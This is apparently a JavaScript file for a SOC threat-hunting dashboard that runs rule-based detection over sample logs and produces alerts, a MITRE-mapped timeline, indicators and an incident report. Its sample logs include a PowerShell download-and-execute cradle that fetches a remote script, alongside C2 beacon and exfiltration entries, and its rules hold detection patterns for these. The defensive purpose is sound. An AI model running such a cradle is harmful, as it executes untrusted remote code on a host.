const sampleLogs = `2026-06-19T08:03:16Z auth gateway-01 user=alex result=failed src=45.91.83.12 geo=RU reason=bad_password
2026-06-19T08:03:22Z auth gateway-01 user=alex result=failed src=45.91.83.12 geo=RU reason=bad_password
2026-06-19T08:03:30Z auth gateway-01 user=alex result=failed src=45.91.83.12 geo=RU reason=bad_password
2026-06-19T08:04:02Z auth gateway-01 user=alex result=success src=45.91.83.12 geo=RU mfa=push_approved
2026-06-19T08:05:44Z endpoint ws-204 process=powershell.exe command="IEX(New-Object Net.WebClient).DownloadString('http://185.199.109.133/a.ps1')" user=alex
2026-06-19T08:06:18Z edr ws-204 alert=malware hash=44d88612fea8a8f36de82e1278abb02f file=invoice_update.exe verdict=suspicious
2026-06-19T08:07:11Z network proxy-03 dst=185.199.109.133 port=443 bytes_out=842112 beacon=true host=ws-204
2026-06-19T08:09:51Z identity okta user=alex action=role_grant target=finance-admin result=success
2026-06-19T08:11:08Z cloud aws user=alex action=CreateAccessKey account=prod-finance result=success
2026-06-19T08:14:32Z storage s3 bucket=finance-quarterly host=ws-204 bytes_out=98304120 dst=185.199.109.133 action=bulk_download
2026-06-19T08:18:12Z firewall edge-02 action=blocked src=ws-204 dst=185.199.109.133 signature=c2_known
2026-06-19T08:26:48Z auth vpn user=maria result=success src=13.57.21.3 geo=US mfa=passed`;

const rules = [
  {
    id: "credential-access",
    name: "Repeated failed login followed by success",
    tactic: "Credential Access",
    technique: "T1110 Brute Force",
    severity: 84,
    match: (lines) => {
      const failedByUser = new Map();
      let success = null;
      lines.forEach((line) => {
        const user = pick(line, "user");
        if (!user) return;
        if (line.includes("result=failed")) {
          failedByUser.set(user, (failedByUser.get(user) || 0) + 1);
        }
        if (line.includes("result=success") && (failedByUser.get(user) || 0) >= 3) success = line;
      });
      return success;
    },
    summary: "A burst of failed attempts was followed by a successful login for the same identity.",
    mitigation: "Reset the affected password, revoke active sessions, and require phishing-resistant MFA."
  },
  {
    id: "execution",
    name: "Suspicious PowerShell download cradle",
    tactic: "Execution",
    technique: "T1059.001 PowerShell",
    severity: 91,
    match: (lines) => lines.find((line) => /powershell|downloadstring|iex/i.test(line)),
    summary: "Endpoint telemetry shows PowerShell retrieving and executing remote content.",
    mitigation: "Isolate the host, block the remote URL/IP, and review script block logs."
  },
  {
    id: "malware",
    name: "Suspicious file reputation",
    tactic: "Defense Evasion",
    technique: "T1204 User Execution",
    severity: 78,
    match: (lines) => lines.find((line) => /malware|verdict=suspicious|hash=/i.test(line)),
    summary: "A suspicious executable or hash appeared in endpoint telemetry.",
    mitigation: "Quarantine the file, collect the hash, and sweep endpoints for matching artifacts."
  },
  {
    id: "c2",
    name: "Command and control beacon",
    tactic: "Command and Control",
    technique: "T1071 Web Protocols",
    severity: 93,
    match: (lines) => lines.find((line) => /beacon=true|signature=c2_known|c2/i.test(line)),
    summary: "Network telemetry shows beaconing or a known command-and-control signature.",
    mitigation: "Block the destination, preserve packet metadata, and isolate the speaking host."
  },
  {
    id: "privilege-escalation",
    name: "Unexpected privileged role grant",
    tactic: "Privilege Escalation",
    technique: "T1098 Account Manipulation",
    severity: 88,
    match: (lines) => lines.find((line) => /role_grant|admin|privilege/i.test(line)),
    summary: "An identity received elevated access during the suspicious session window.",
    mitigation: "Remove the granted role, audit recent admin changes, and rotate delegated credentials."
  },
  {
    id: "exfiltration",
    name: "Large outbound data transfer",
    tactic: "Exfiltration",
    technique: "T1041 Exfiltration Over C2 Channel",
    severity: 95,
    match: (lines) => lines.find((line) => /bulk_download|bytes_out=([5-9][0-9]{7,}|[1-9][0-9]{8,})/i.test(line)),
    summary: "A large transfer or bulk storage download occurred after account compromise indicators.",
    mitigation: "Disable access keys, review object access logs, and snapshot affected cloud resources."
  }
];

const state = {
  alerts: [],
  timeline: [],
  indicators: [],
  mitigations: [],
  contained: false,
  running: false
};

const els = {
  logInput: document.querySelector("#logInput"),
  alertList: document.querySelector("#alertList"),
  timeline: document.querySelector("#timeline"),
  indicatorTable: document.querySelector("#indicatorTable"),
  mitigationList: document.querySelector("#mitigationList"),
  reportOutput: document.querySelector("#reportOutput"),
  metricAlerts: document.querySelector("#metricAlerts"),
  metricRisk: document.querySelector("#metricRisk"),
  metricAssets: document.querySelector("#metricAssets"),
  metricTactics: document.querySelector("#metricTactics"),
  metricAlertsDelta: document.querySelector("#metricAlertsDelta"),
  queuePill: document.querySelector("#queuePill"),
  campaignPill: document.querySelector("#campaignPill"),
  timelinePill: document.querySelector("#timelinePill"),
  toast: document.querySelector("#toast"),
  canvas: document.querySelector("#attackCanvas")
};

function pick(line, key) {
  const match = line.match(new RegExp(`${key}=([^\\s]+)`));
  return match ? match[1].replaceAll('"', "") : "";
}

function unique(values) {
  return [...new Set(values.filter(Boolean))];
}

function parseLogLines(raw) {
  return raw
    .split(/\r?\n/)
    .map((line) => line.trim())
    .filter(Boolean);
}

function runDetection(raw) {
  const lines = parseLogLines(raw);
  const detected = rules
    .map((rule) => {
      const evidence = rule.match(lines);
      if (!evidence) return null;
      const user = pick(evidence, "user") || "unknown-user";
      const host = pick(evidence, "host") || pick(evidence, "gateway") || pick(evidence, "bucket") || "unknown-asset";
      const src = pick(evidence, "src");
      const dst = pick(evidence, "dst");
      const hash = pick(evidence, "hash");
      const triageBoost = evidence.includes("prod") || evidence.includes("finance") ? 6 : 0;
      return {
        ...rule,
        ruleKey: rule.id,
        evidence,
        user,
        host,
        src,
        dst,
        hash,
        score: Math.min(99, rule.severity + triageBoost),
        id: `${rule.id}-${Math.abs(hashCode(evidence))}`
      };
    })
    .filter(Boolean)
    .sort((a, b) => b.score - a.score);

  state.alerts = detected;
  state.timeline = buildTimeline(detected, lines);
  state.indicators = buildIndicators(detected, lines);
  state.mitigations = buildMitigations(detected);
  state.contained = false;
  render();
}

function buildTimeline(alerts, lines) {
  const fallback = lines.slice(0, 5).map((line, index) => ({
    title: `Telemetry event ${index + 1}`,
    detail: line,
    tactic: "Observed"
  }));
  if (!alerts.length) return fallback;
  return alerts
    .slice()
    .sort((a, b) => rules.findIndex((rule) => rule.id === a.ruleKey) - rules.findIndex((rule) => rule.id === b.ruleKey))
    .map((alert) => ({
      title: alert.name,
      detail: alert.summary,
      tactic: alert.tactic,
      evidence: alert.evidence
    }));
}

function buildIndicators(alerts, lines) {
  const allText = lines.join(" ");
  const ips = unique([...allText.matchAll(/\b(?:\d{1,3}\.){3}\d{1,3}\b/g)].map((m) => m[0]));
  const hashes = unique([...allText.matchAll(/\b[a-f0-9]{32,64}\b/gi)].map((m) => m[0]));
  const users = unique(lines.map((line) => pick(line, "user")));
  const hosts = unique(lines.map((line) => pick(line, "host") || pick(line, "gateway")));
  const techniques = unique(alerts.map((alert) => alert.technique));
  return [
    ["Users", users.join(", ") || "None"],
    ["Assets", hosts.join(", ") || "None"],
    ["IPs", ips.join(", ") || "None"],
    ["Hashes", hashes.join(", ") || "None"],
    ["MITRE", techniques.join(", ") || "No mapping"]
  ];
}

function buildMitigations(alerts) {
  if (!alerts.length) {
    return [
      {
        title: "Keep monitoring baseline",
        text: "No high-risk sequence was detected in the current log set.",
        owner: "SOC"
      }
    ];
  }
  const base = alerts.map((alert) => ({
    title: alert.name,
    text: alert.mitigation,
    owner: alert.score >= 90 ? "Incident Commander" : "SOC Analyst"
  }));
  return [
    {
      title: "Open priority incident",
      text: "Create a high-priority incident, attach the campaign graph, and preserve raw logs for review.",
      owner: "SOC Lead"
    },
    ...base
  ];
}

function hashCode(value) {
  return value.split("").reduce((hash, char) => (hash << 5) - hash + char.charCodeAt(0), 0);
}

async function runPipeline() {
  if (state.running) return;
  state.running = true;
  const agents = ["detect", "triage", "investigate", "mitigate", "report"];
  for (const agent of agents) {
    document.querySelectorAll(".agent").forEach((item) => item.classList.toggle("active", item.dataset.agent === agent));
    await new Promise((resolve) => setTimeout(resolve, 230));
    if (agent === "detect") runDetection(els.logInput.value);
  }
  state.running = false;
  showToast("Hunt completed. SOC report is ready.");
}

function render() {
  const risk = state.alerts[0]?.score || 0;
  const tactics = unique(state.alerts.map((alert) => alert.tactic));
  const assetSet = new Set();
  state.alerts.forEach((alert) => {
    [alert.host, alert.user].filter(Boolean).forEach((item) => assetSet.add(item));
  });

  els.metricAlerts.textContent = state.alerts.length;
  els.metricRisk.textContent = risk;
  els.metricAssets.textContent = assetSet.size;
  els.metricTactics.textContent = tactics.length;
  els.metricAlertsDelta.textContent = state.alerts.length ? "Prioritized by triage agent" : "No active alert";
  els.queuePill.textContent = `${state.alerts.length} queued`;
  els.campaignPill.textContent = risk >= 90 ? "Active campaign" : state.alerts.length ? "Suspicious sequence" : "No campaign";
  els.timelinePill.textContent = state.timeline.length ? `${state.timeline.length} events` : "Idle";

  renderAlerts();
  renderTimeline();
  renderIndicators();
  renderMitigations();
  renderReport();
  drawAttackCanvas();
}

function renderAlerts() {
  els.alertList.innerHTML =
    state.alerts
      .map(
        (alert) => `
        <article class="alert-card">
          <header>
            <strong>${escapeHtml(alert.name)}</strong>
            <span class="score">${alert.score}</span>
          </header>
          <p>${escapeHtml(alert.summary)}</p>
          <div class="alert-meta">
            <span class="tag">${escapeHtml(alert.tactic)}</span>
            <span class="tag">${escapeHtml(alert.technique)}</span>
            <span class="tag">${escapeHtml(alert.user)}</span>
          </div>
        </article>`
      )
      .join("") || `<article class="alert-card"><strong>No alert detected</strong><p>Run a hunt to populate the queue.</p></article>`;
}

function renderTimeline() {
  els.timeline.innerHTML =
    state.timeline
      .map(
        (event, index) => `
        <li data-step="${index + 1}">
          <strong>${escapeHtml(event.title)}</strong>
          <span>${escapeHtml(event.detail)}</span>
          <span class="tag">${escapeHtml(event.tactic)}</span>
        </li>`
      )
      .join("") || `<li data-step="1"><strong>Awaiting telemetry</strong><span>Run a hunt to trace the attack path.</span></li>`;
}

function renderIndicators() {
  els.indicatorTable.innerHTML = state.indicators
    .map(
      ([name, value]) => `
      <div class="indicator-row">
        <strong>${escapeHtml(name)}</strong>
        <span>${escapeHtml(value)}</span>
      </div>`
    )
    .join("");
}

function renderMitigations() {
  els.mitigationList.innerHTML = state.mitigations
    .map(
      (item, index) => `
      <label class="mitigation-card ${state.contained ? "complete" : ""}">
        <input type="checkbox" ${state.contained ? "checked" : ""} data-mitigation="${index}" />
        <span>
          <strong>${escapeHtml(item.title)}</strong>
          <p>${escapeHtml(item.text)}</p>
        </span>
        <span class="tag">${escapeHtml(item.owner)}</span>
      </label>`
    )
    .join("");
}

function renderReport() {
  const top = state.alerts[0];
  const alertLines = state.alerts.length
    ? state.alerts.map((alert) => `- ${alert.name} | score ${alert.score} | ${alert.technique}`).join("\n")
    : "- No high-confidence alerts detected";
  const mitigationLines = state.mitigations.map((item) => `- ${item.owner}: ${item.text}`).join("\n");
  const indicatorLines = state.indicators.map(([name, value]) => `- ${name}: ${value}`).join("\n");
  els.reportOutput.textContent = `SOC INCIDENT NOTIFICATION
Generated: ${new Date().toLocaleString()}
Status: ${state.contained ? "Contained" : state.alerts.length ? "Action required" : "Monitoring"}
Priority: ${top ? top.score : 0}

Executive Summary
${top ? top.summary : "The current telemetry did not produce a high-risk correlated campaign."}

Prioritized Alerts
${alertLines}

Indicators
${indicatorLines || "- No indicators extracted"}

Recommended Response
${mitigationLines || "- Continue monitoring"}

Agent Chain
- Detection Agent: parsed SIEM-style telemetry and matched behavior rules
- Triage Agent: ranked alerts by severity and business context
- Investigation Agent: mapped evidence to an attack timeline
- Mitigation Agent: generated containment and recovery steps
- Reporting Agent: prepared this SOC-ready notification`;
}

function drawAttackCanvas() {
  const canvas = els.canvas;
  const ctx = canvas.getContext("2d");
  const width = canvas.width;
  const height = canvas.height;
  ctx.clearRect(0, 0, width, height);
  ctx.fillStyle = "#fbfaf5";
  ctx.fillRect(0, 0, width, height);

  const nodes = state.alerts.length
    ? [
        ["Identity", 95, 92, "#0d7b7c"],
        ["Endpoint", 255, 178, "#b97613"],
        ["C2", 470, 120, "#b43c38"],
        ["Cloud", 610, 250, "#2f7d4f"],
        ["Data", 790, 172, "#1f2c29"]
      ]
    : [
        ["SIEM", 120, 190, "#0d7b7c"],
        ["Agent", 345, 190, "#b97613"],
        ["SOC", 590, 190, "#2f7d4f"]
      ];

  ctx.lineWidth = 3;
  ctx.strokeStyle = state.alerts.length ? "#b43c38" : "#b8b0a2";
  ctx.setLineDash(state.alerts.length ? [] : [8, 8]);
  ctx.beginPath();
  nodes.forEach((node, index) => {
    if (index === 0) ctx.moveTo(node[1], node[2]);
    else ctx.lineTo(node[1], node[2]);
  });
  ctx.stroke();
  ctx.setLineDash([]);

  nodes.forEach(([label, x, y, color], index) => {
    ctx.beginPath();
    ctx.fillStyle = color;
    ctx.arc(x, y, 34, 0, Math.PI * 2);
    ctx.fill();
    ctx.fillStyle = "#fff";
    ctx.font = "800 13px Inter, sans-serif";
    ctx.textAlign = "center";
    ctx.fillText(String(index + 1).padStart(2, "0"), x, y + 4);
    ctx.fillStyle = "#1c2522";
    ctx.font = "800 16px Inter, sans-serif";
    ctx.fillText(label, x, y + 62);
  });

  ctx.textAlign = "left";
  ctx.fillStyle = "#68736d";
  ctx.font = "700 14px Inter, sans-serif";
  ctx.fillText(
    state.alerts.length ? "Correlated telemetry path across identity, endpoint, network, and cloud." : "Run a hunt to render the correlated attack path.",
    28,
    height - 30
  );
}

function escapeHtml(value) {
  return String(value)
    .replaceAll("&", "&amp;")
    .replaceAll("<", "&lt;")
    .replaceAll(">", "&gt;")
    .replaceAll('"', "&quot;")
    .replaceAll("'", "&#039;");
}

function showToast(message) {
  els.toast.textContent = message;
  els.toast.classList.add("show");
  window.setTimeout(() => els.toast.classList.remove("show"), 2600);
}

function setView(target) {
  document.querySelectorAll(".view").forEach((view) => view.classList.toggle("active", view.id === target));
  document.querySelectorAll(".nav-item").forEach((item) => item.classList.toggle("active", item.dataset.target === target));
}

document.querySelectorAll(".nav-item").forEach((button) => {
  button.addEventListener("click", () => setView(button.dataset.target));
});

document.querySelectorAll("[data-log-mode]").forEach((button) => {
  button.addEventListener("click", () => {
    document.querySelectorAll("[data-log-mode]").forEach((item) => item.classList.toggle("active", item === button));
    if (button.dataset.logMode === "custom") {
      els.logInput.focus();
      els.logInput.select();
    }
  });
});

document.querySelector("#loadSampleBtn").addEventListener("click", () => {
  els.logInput.value = sampleLogs;
  showToast("Sample telemetry loaded.");
});

document.querySelector("#analyzeBtn").addEventListener("click", runPipeline);
document.querySelector("#runHuntBtn").addEventListener("click", runPipeline);

document.querySelector("#markDoneBtn").addEventListener("click", () => {
  state.contained = true;
  renderMitigations();
  renderReport();
  showToast("Mitigation plan marked contained.");
});

document.querySelector("#copyReportBtn").addEventListener("click", async () => {
  try {
    await navigator.clipboard.writeText(els.reportOutput.textContent);
    showToast("SOC report copied.");
  } catch {
    showToast("Copy is blocked by this browser. Download is available.");
  }
});

document.querySelector("#downloadReportBtn").addEventListener("click", () => {
  const blob = new Blob([els.reportOutput.textContent], { type: "text/plain;charset=utf-8" });
  const url = URL.createObjectURL(blob);
  const anchor = document.createElement("a");
  anchor.href = url;
  anchor.download = "sentinelflow-soc-report.txt";
  anchor.click();
  URL.revokeObjectURL(url);
});

window.addEventListener("resize", drawAttackCanvas);

els.logInput.value = sampleLogs;
runDetection(sampleLogs);
